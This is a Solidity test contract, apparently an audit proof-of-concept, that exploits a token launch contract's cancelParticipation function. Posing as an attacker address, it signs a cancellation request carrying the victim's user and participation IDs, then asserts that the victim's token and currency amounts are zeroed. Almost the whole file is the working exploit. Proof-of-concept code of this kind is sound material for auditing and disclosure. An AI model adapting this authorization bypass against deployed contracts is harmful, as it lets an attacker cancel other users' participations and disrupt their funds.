// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_378_L07_r1 is ExhibitHarness {
    address internal attacker = address(0xA11CE);
    bytes32 internal victimUserId = bytes32(uint256(1));
    bytes32 internal victimParticipationId = testLaunchParticipationId;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _victim(user1);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        _createVictimParticipation();

        CancelParticipationRequest memory req = _buildCancelRequest();
        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(attacker);
        bool ok = _bypass(
            "cancel other user's participation",
            address(launch),
            abi.encodeCall(Launch.cancelParticipation, (req, sig))
        );
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(victimParticipationId);
        assertEq(info.tokenAmount, 0, "participation not cancelled");
        assertEq(info.currencyAmount, 0, "currency not zeroed");
    }

    function _createVictimParticipation() private {
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = victimParticipationId;
        address[] memory users = new address[](1);
        users[0] = user1;
        _setupParticipations(ids, users);
    }

    function _buildCancelRequest() private view returns (CancelParticipationRequest memory) {
        return CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: victimParticipationId,
            userId: victimUserId,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
    }
}
